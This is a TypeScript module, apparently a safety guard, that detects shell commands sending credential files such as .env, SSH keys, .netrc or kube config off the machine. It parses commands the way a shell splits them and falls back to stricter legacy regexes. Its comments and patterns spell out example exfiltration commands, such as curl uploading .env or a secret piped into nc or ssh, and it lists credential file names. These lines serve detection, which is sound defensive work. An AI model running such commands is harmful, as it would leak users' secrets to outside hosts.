/**
 * "Sends a secret off this machine": does a network command, in ITS OWN operands, name a credential file.
 *
 * The three rules this replaces were one regex each: a network word (`curl`, `wget`, `nc`, `scp`, `rsync`), then
 * anything up to the end of the whole command, then a file name like `.env` (and the reverse for `… | ssh`). So a
 * `curl` status check at the top of a command and a `grep … .env` six commands later were "sending a secret", and so
 * was a quoted grep pattern `"mysql\|ssh"` after `cat .env.example`. On this project's own ledger, 30 days to
 * 16.12.2026: 11 commands refused, 9 of them for a word in a different command (§5 of the PR; the two real ones
 * piped a remote `.env` into `ssh`).
 *
 * The question is now asked per SIMPLE COMMAND, read the way a shell splits the text (quotes, `$( )`, backticks,
 * subshells, comments, heredocs, `; & | \n`):
 *
 *  - `curl` / `wget` / `nc`: a credential file name from the command word to the end of that simple command,
 *    its quoted arguments, substitutions, redirections and heredoc body included (`curl -d @.env`, `-F f=@.env`,
 *    `-T id_rsa`, `curl -d "$(cat .env)"`, `nc h 80 < .env`, `curl -d @- <<EOF … EOF`). Not counted: a plain URL
 *    (`https://host/app/.env` is a path on THEIR machine) and the argument of an option that names where output
 *    goes or how it is printed (`-o`, `-O`, `-D`, `-w`);
 *  - `scp` / `rsync` with a remote operand: the same, to the end of that simple command;
 *  - `… | nc|ncat|curl|ssh`: a credential file name in an earlier stage of the SAME pipeline, where `|` is a pipe
 *    the shell sees (not `\|` inside a quoted pattern);
 *  - a quoted string, a substitution or a heredoc body is also read as a script of its own (`ssh host 'curl -T .env
 *    x'`, `bash -c "…"`), four levels deep; and a credential file among the outer command's own words while a
 *    network command sits inside its quotes still counts (`ssh host "curl -T - x" < .env`).
 *
 * Whenever the text cannot be read with confidence (a quote or substitution that never closes, a heredoc without
 * its terminator, more than MAX_CHARS, nesting past the depth limit) the old whole-command regexes decide: the
 * fallback is the stricter reading. Pure and linear: every character is visited a bounded number of times per
 * nesting level.
 */

/** Credential file names. `.env.example` / `.sample` / `.template` / `.dist` are documentation, as in the path guard. */
export const SECRET_FILES = "(\\.env\\b(?!\\.(?:example|sample|template|dist)\\b)|id_(?:[rd]sa|ecdsa|ed25519)\\b|\\.pem\\b|credentials|\\.netrc\\b|\\.npmrc\\b|\\.kube/config\\b|\\.config/gh/|identity\\.key\\b|device-x25519\\.key\\b|\\.dpapi\\b)";
/** The same list as the rules had it before this reader (no documentation exemption): what the fallback uses. */
const LEGACY_FILES = "(\\.env\\b|id_(?:[rd]sa|ecdsa|ed25519)\\b|\\.pem\\b|credentials|\\.netrc\\b|\\.npmrc\\b|\\.kube/config\\b|\\.config/gh/|identity\\.key\\b|device-x25519\\.key\\b|\\.dpapi\\b)";

const upTo = (start: string, cls: string): string => `(?:(?!${start})${cls})*`;
const LEGACY = [
  new RegExp(`\\b(curl|wget|nc)\\b${upTo("\\b(?:curl|wget|nc)\\b", "[\\s\\S]")}${LEGACY_FILES}`),
  new RegExp(`\\b(scp|rsync)\\b(?=(?:(?!\\b(?:scp|rsync)\\b)[^|;&\\n])*?(?:\\S:\\S|://|[$\\x60]))${upTo("\\b(?:scp|rsync)\\b", "[\\s\\S]")}${LEGACY_FILES}`),
  new RegExp(`${LEGACY_FILES}${upTo(LEGACY_FILES, "[\\s\\S]")}\\|\\s*(nc|ncat|curl|ssh)\\b`),
];
/** The rules as they were: a network word and a credential file name anywhere after it (or before a `| ssh`). */
export function legacySecretEgress(command: string): boolean {
  return LEGACY.some((re) => re.test(command));
}

const SECRET = new RegExp(SECRET_FILES);
const NET_ANY = /\b(?:curl|wget|nc|ncat|scp|rsync|ssh)\b/;
const FETCH = /\b(?:curl|wget|nc)\b/;
const COPY = /\b(?:scp|rsync)\b/;
const NESTED_NET = /\b(?:curl|wget|nc|scp|rsync)\b/;
const REMOTE_OPERAND = /\S:\S|:\/\/|[$\x60]/;
const PIPE_SINK = /^\s*(?:nc|ncat|curl|ssh)\b/;
/** A plain URL word: nothing in it is expanded, so it names a path on the server, not a local file. `file://` is a local file. */
const URL_WORD = /(?<![A-Za-z0-9+.-])(?![Ff][Ii][Ll][Ee]:)[A-Za-z][A-Za-z0-9+.-]{0,15}:\/\/[^\s"'$\x60\\<>|;&()]*/g;
/** `-o FILE`, `-O FILE`, `-D FILE`, `-w FORMAT` (short clusters and long forms): where output goes, how it is printed. */
const OUTPUT_OPTION = /(?<=\s)(?:-[A-Za-z]{0,8}[owDO]|--output|--output-document|--dump-header|--write-out)(?:[ \t]+|=)(?:\\?"[^"$\x60\n]*"|'[^'\n]*'|[^\s"'$\x60@<>|;&()]+)/g;

const MAX_CHARS = 262_144;
const MAX_DEPTH = 4;

type Region = { from: number; to: number; text: string };
type Stage = { from: number; to: number; regions: Region[]; bodies: string[] };

/** Split `text` into pipelines of stages; `null` when it cannot be read (unbalanced, heredoc without an end). */
function split(text: string): Stage[][] | null {
  const n = text.length;
  const pipelines: Stage[][] = [];
  let pipeline: Stage[] = [];
  let stage: Stage = { from: 0, to: 0, regions: [] , bodies: [] };
  const stack: string[] = []; // "(" substitution or subshell, '"' double quote, "`" backtick
  let regionFrom = -1;
  const pending: Array<{ word: string; stage: Stage }> = [];
  const endStage = (at: number): void => { stage.to = at; pipeline.push(stage); stage = { from: at + 1, to: at + 1, regions: [], bodies: [] }; };
  const endPipeline = (at: number): void => { endStage(at); pipelines.push(pipeline); pipeline = []; };
  const push = (kind: string, at: number): void => { if (stack.length === 0) regionFrom = at; stack.push(kind); };
  const pop = (at: number): void => {
    stack.pop();
    if (stack.length === 0) { stage.regions.push({ from: regionFrom, to: at + 1, text: unwrap(text.slice(regionFrom, at + 1)) }); regionFrom = -1; }
  };
  for (let i = 0; i < n; i++) {
    const c = text[i]!;
    const top = stack[stack.length - 1];
    if (c === "\\") { i++; continue; }
    if (top === '"') {
      if (c === '"') pop(i);
      else if (c === "$" && text[i + 1] === "(") { push("(", i); i++; }
      else if (c === "`") push("`", i);
      continue;
    }
    if (c === "'") {
      // `$'…'` honours backslashes; a plain '…' does not.
      let j = i + 1;
      if (text[i - 1] === "$") { for (; j < n && text[j] !== "'"; j++) if (text[j] === "\\") j++; }
      else j = text.indexOf("'", i + 1);
      if (j === -1 || j >= n) return null;
      if (stack.length === 0) stage.regions.push({ from: i, to: j + 1, text: text.slice(i + 1, j) });
      i = j;
      continue;
    }
    if (c === '"') { push('"', i); continue; }
    if (c === "`") { if (top === "`") pop(i); else push("`", i); continue; }
    if (c === "(") { push("(", text[i - 1] === "$" ? i - 1 : i); continue; }
    if (c === ")") { if (top === "(") pop(i); continue; } // a stray `)` closes a `case` pattern
    if (c === "#" && (i === 0 || /\s|;/.test(text[i - 1]!))) {
      const nl = text.indexOf("\n", i);
      i = (nl === -1 ? n : nl) - 1;
      continue;
    }
    if (c === "<" && text[i + 1] === "<" && text[i + 2] !== "<" && text[i - 1] !== "<") {
      const m = /^<<-?[ \t]*(?:"([^"\n]+)"|'([^'\n]+)'|\\?([A-Za-z_][\w.-]*))/.exec(text.slice(i, i + 200));
      if (m) {
        if (stack.length) return null; // a heredoc inside a substitution: not read here
        pending.push({ word: (m[1] ?? m[2] ?? m[3])!, stage });
        i += m[0].length - 1;
        continue;
      }
    }
    if (stack.length) continue;
    if (c === "\n") {
      endPipeline(i);
      // Heredoc bodies start on the next line, in the order their markers were written.
      for (const h of pending.splice(0)) {
        let at = i + 1;
        let found = -1;
        while (at <= n) {
          const nl = text.indexOf("\n", at);
          const line = text.slice(at, nl === -1 ? n : nl);
          if (line.trim() === h.word) { found = at; i = (nl === -1 ? n : nl); break; }
          if (nl === -1) break;
          at = nl + 1;
        }
        if (found === -1) return null;
        h.stage.bodies.push(text.slice(stage.from, found));
        stage.from = stage.to = i + 1;
      }
      continue;
    }
    if (c === ";") { endPipeline(i); continue; }
    if (c === "&") {
      if (text[i - 1] === ">" || text[i - 1] === "<" || text[i + 1] === ">") continue; // 2>&1, <&3, &>file
      if (text[i + 1] === "&") { endPipeline(i); stage.from = i + 2; i++; } else endPipeline(i);
      continue;
    }
    if (c === "|") {
      if (text[i + 1] === "|") { endPipeline(i); stage.from = i + 2; i++; }
      else { endStage(i); if (text[i + 1] === "&") { stage.from = i + 2; i++; } }
      continue;
    }
  }
  if (stack.length || pending.length) return null;
  endPipeline(n);
  return pipelines;
}

/** The inside of a quoted string or substitution, as the script a shell would hand on. */
function unwrap(raw: string): string {
  if (raw.startsWith("$(")) return raw.slice(2, -1);
  if (raw.startsWith("(") || raw.startsWith("`")) return raw.slice(1, -1);
  return raw.slice(1, -1).replace(/\\(["\\$\x60])/g, "$1");
}

function scan(text: string, depth: number): boolean {
  if (!NET_ANY.test(text) || !SECRET.test(text)) return false;
  if (depth > MAX_DEPTH) return legacySecretEgress(text);
  const pipelines = split(text);
  if (pipelines === null) return legacySecretEgress(text);
  for (const pipeline of pipelines) {
    let secretUpstream = false;
    for (const s of pipeline) {
      const raw = text.slice(s.from, s.to);
      const all = s.bodies.length ? `${raw}\n${s.bodies.join("\n")}` : raw;
      const hasSecret = SECRET.test(all);
      // The stage's own words: quoted strings and substitutions blanked, same offsets.
      let own = raw;
      if (s.regions.length) {
        const parts: string[] = [];
        let at = s.from;
        for (const r of s.regions) { parts.push(text.slice(at, r.from), " ".repeat(r.to - r.from)); at = r.to; }
        parts.push(text.slice(at, s.to));
        own = parts.join("");
      }
      if (secretUpstream && PIPE_SINK.test(own)) return true;
      if (hasSecret) {
        const fetch = FETCH.exec(own);
        if (fetch && SECRET.test(all.slice(fetch.index).replace(URL_WORD, " ").replace(OUTPUT_OPTION, " "))) return true;
        const copy = COPY.exec(own);
        if (copy) { const seg = all.slice(copy.index); if (REMOTE_OPERAND.test(seg) && SECRET.test(seg)) return true; }
        // A network command inside this command's quotes, and a credential file among its own words AFTER it
        // (`ssh host "curl -T - x" < .env`). Before it, the file is how the outer command logs in (`ssh -i id_ed25519 host '…'`).
        const nested = s.regions.find((r) => NESTED_NET.test(r.text));
        if (nested && SECRET.test(own.slice(nested.to - s.from))) return true;
        secretUpstream = true;
      }
      for (const r of s.regions) if (scan(r.text, depth + 1)) return true;
      for (const b of s.bodies) if (scan(b, depth + 1)) return true;
    }
  }
  return false;
}

/** Does `command` send a credential file off this machine (see the file comment for what counts). */
export function sendsSecretFile(command: string): boolean {
  if (command.length > MAX_CHARS) return legacySecretEgress(command);
  return scan(command.includes("\\\n") ? command.replace(/\\\r?\n/g, "") : command, 0);
}
